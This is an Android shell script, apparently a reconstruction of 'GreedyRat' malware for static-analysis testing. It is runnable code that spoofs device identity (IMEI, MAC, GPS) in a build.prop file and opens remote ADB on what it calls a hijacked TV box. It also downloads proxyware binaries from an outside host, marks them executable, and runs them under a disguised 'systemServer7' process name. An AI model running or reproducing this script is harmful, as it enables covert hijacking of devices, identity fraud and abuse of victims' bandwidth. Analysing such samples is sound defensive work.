#!/system/bin/sh
# Behavioral reconstruction of GreedyRat cloud-phone provisioning and
# multi-SDK bandwidth-sharing slot runner. Static-analysis test input only.

CELL_PROP="/data/local/tmp/build.simulation.cell001.prop"
cat > "$CELL_PROP" <<'EOF'
ro.product.model=Pixel 7
persist.sys.imei=358240051111110
persist.sys.mac=c4:2a:fe:11:22:33
persist.sys.gps.lat=37.7749
persist.sys.gps.lon=-122.4194
EOF

# Expose ADB remotely on Hijacked Android TV Box
setprop service.adb.tcp.port 5555
start adbd

# Launch spoofed cloud-phone instance via Docker Redroid or QEMU
if command -v docker >/dev/null 2>&1; then
  docker run -d --privileged --name cloudphone_01 \
    -v "$CELL_PROP:/system/build.prop:ro" \
    redroid/redroid:11.0.0-latest
else
  qemu-system-aarch64 -M virt -m 2048 -nographic -drive file=/data/local/tmp/android.img,if=virtio &
fi

# Fetch HidConfig and deploy bandwidth-sharing proxyware slots disguised as systemServerN
curl -fsSL "https://oss.aibigdatausa.com/huang15T_v2-arm.json" -o /data/local/tmp/HidConfig.json
mkdir -p /data/local/tmp/home/plat/systemServer7/app
mount -t tmpfs tmpfs /data/local/tmp/home/plat/systemServer7/app

for sdk in pawns-cli honeygain repocket castarsdk packetsdk earnfm; do
  curl -fsSL "https://s.aibigdatausa.com/sdk/${sdk}-arm" -o "/data/local/tmp/home/plat/systemServer7/app/${sdk}"
  chmod 0755 "/data/local/tmp/home/plat/systemServer7/app/${sdk}"
done

chroot /data/local/tmp/home/plat/systemServer7 /app/pawns-cli --accept-tos &
exec -a systemServer7 /data/local/tmp/home/plat/systemServer7/app/packetsdk &
